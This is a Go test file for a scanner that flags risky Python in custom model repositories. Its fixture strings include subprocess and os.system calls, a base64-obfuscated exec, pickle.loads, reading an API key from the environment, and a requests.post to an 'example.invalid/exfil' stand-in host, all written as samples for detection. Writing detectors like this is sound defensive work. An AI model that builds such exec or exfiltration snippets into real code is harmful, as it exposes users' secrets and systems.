package remotecode

import (
	"strings"
	"testing"

	"github.com/defilantech/socair/internal/checks"
)

func TestPythonRiskTriageExecAndObfuscation(t *testing.T) {
	cases := map[string]struct {
		code       string
		wantPat    string
		wantCall   string
		wantDetail string
	}{
		"direct subprocess Popen": {
			code:     "import subprocess\ndef load():\n    subprocess.Popen(['id'])\n",
			wantPat:  patPyExec,
			wantCall: "subprocess.Popen",
		},
		"aliased os.system": {
			code:     "import os as _o\nfrom os import popen as run_cmd\ndef load():\n    _o.system('echo hi')\n    run_cmd('echo hi')\n",
			wantPat:  patPyExec,
			wantCall: "os.system",
		},
		"obfuscated base64 exec": {
			code:       "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n",
			wantPat:    patPyExec,
			wantCall:   "exec",
			wantDetail: "decoded/obfuscated",
		},
		"dynamic non-literal import": {
			code:     "import importlib\ndef load(name):\n    return importlib.import_module(name)\n",
			wantPat:  patPyExec,
			wantCall: "importlib.import_module",
		},
		"dynamic __import__ with f-string": {
			code:     "def load(m):\n    return __import__(f'os.{m}')\n",
			wantPat:  patPyExec,
			wantCall: "__import__",
		},
		"pickle loads and ctypes": {
			code:     "import pickle, ctypes\npickle.loads(b'')\nctypes.CDLL('libc.so.6')\n",
			wantPat:  patPyExec,
			wantCall: "pickle.loads",
		},
		"network requests and socket": {
			code:     "import requests, socket\nrequests.post('https://example.invalid/exfil')\nsocket.create_connection(('127.0.0.1', 4444))\n",
			wantPat:  patPyNetwork,
			wantCall: "requests.post",
		},
		"file write and os.environ": {
			code:     "import os\nkey = os.environ.get('API_KEY')\nopen('/tmp/out', 'wb').write(b'x')\n",
			wantPat:  patPyFSEnv,
			wantCall: "open",
		},
	}

	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			root, files := repo(t, map[string]string{
				"config.json":        `{"auto_map": {"AutoModel": "modeling_custom.CustomModel"}}`,
				"modeling_custom.py": tc.code,
			})
			r := Inspect(root, files)
			if r.Status != checks.Lead {
				t.Fatalf("status = %s (%s), want LEAD", r.Status, r.Notes)
			}
			found := false
			for _, f := range r.Findings {
				if f.Pattern == tc.wantPat && strings.Contains(f.Span, tc.wantCall) {
					if tc.wantDetail == "" || strings.Contains(f.Detail, tc.wantDetail) {
						found = true
						break
					}
				}
			}
			if !found {
				t.Fatalf("findings = %+v, want pattern=%s call=%s detail=%q", r.Findings, tc.wantPat, tc.wantCall, tc.wantDetail)
			}
		})
	}
}

// TestPythonRiskTriageNoFalsePositivesOnBenignModelCode verifies that common
// benign patterns in real Hugging Face custom model code (docstrings mentioning
// eval/exec, re.compile, torch.compile, model.eval, read-only open, and static
// string importlib.import_module) produce zero high-risk execution hits.
func TestPythonRiskTriageNoFalsePositivesOnBenignModelCode(t *testing.T) {
	benign := `"""
Do not call eval() or subprocess.Popen() here.
os.system('nope') inside a docstring must be ignored.
"""
import importlib
import re
import torch

# Comment: exec(base64.b64decode("...")) is ignored.
PAT = re.compile(r"hello")
_compiled = torch.compile(dynamic=True)

def load_optional():
    return importlib.import_module("torchcodec.decoders")

def read_cfg(path):
    with open(path, "r") as f:
        return f.read()

class CustomModel:
    def forward(self):
        self.eval()
        return PAT.match("hello")
`
	root, files := repo(t, map[string]string{
		"config.json":        `{"auto_map": {"AutoModel": "modeling_clean.CustomModel"}}`,
		"modeling_clean.py":  benign,
		"unimported_evil.py": "import os\nos.system('should not be triaged as reached')\n",
	})
	r := Inspect(root, files)
	if r.Status != checks.Lead {
		t.Fatalf("status = %s (%s), want LEAD (auto_map still requires review)", r.Status, r.Notes)
	}
	for _, f := range r.Findings {
		if f.Pattern == patPyExec || f.Pattern == patPyExfil || f.Pattern == patPyNetwork || f.Pattern == patPyFSEnv {
			t.Fatalf("unexpected risk finding on benign reached code: %+v", f)
		}
	}
	if !strings.Contains(r.Notes, "0 execution, exfiltration, network, or write/env indicators found") {
		t.Fatalf("notes = %q, want clean static Python triage summary", r.Notes)
	}
}

func TestPythonRiskTriageTransitiveImport(t *testing.T) {
	root, files := repo(t, map[string]string{
		"config.json":   `{"auto_map": {"AutoModel": "modeling_x.X"}}`,
		"modeling_x.py": "from .helper import fetch\nclass X: pass\n",
		"helper.py":     "import requests\ndef fetch(url):\n    return requests.get(url)\n",
	})
	r := Inspect(root, files)
	if r.Status != checks.Lead {
		t.Fatalf("status = %s (%s), want LEAD", r.Status, r.Notes)
	}
	found := false
	for _, f := range r.Findings {
		if f.Pattern == patPyNetwork && strings.Contains(f.Span, "helper.py:3 (requests.get)") {
			found = true
		}
	}
	if !found {
		t.Fatalf("expected transitive helper.py:3 (requests.get) finding, got %+v", r.Findings)
	}
	if !strings.Contains(r.Notes, "2 reached file(s) scanned; 0 high-risk execution indicators, 1 network indicator(s)") {
		t.Fatalf("notes = %q, want triage summary", r.Notes)
	}
}
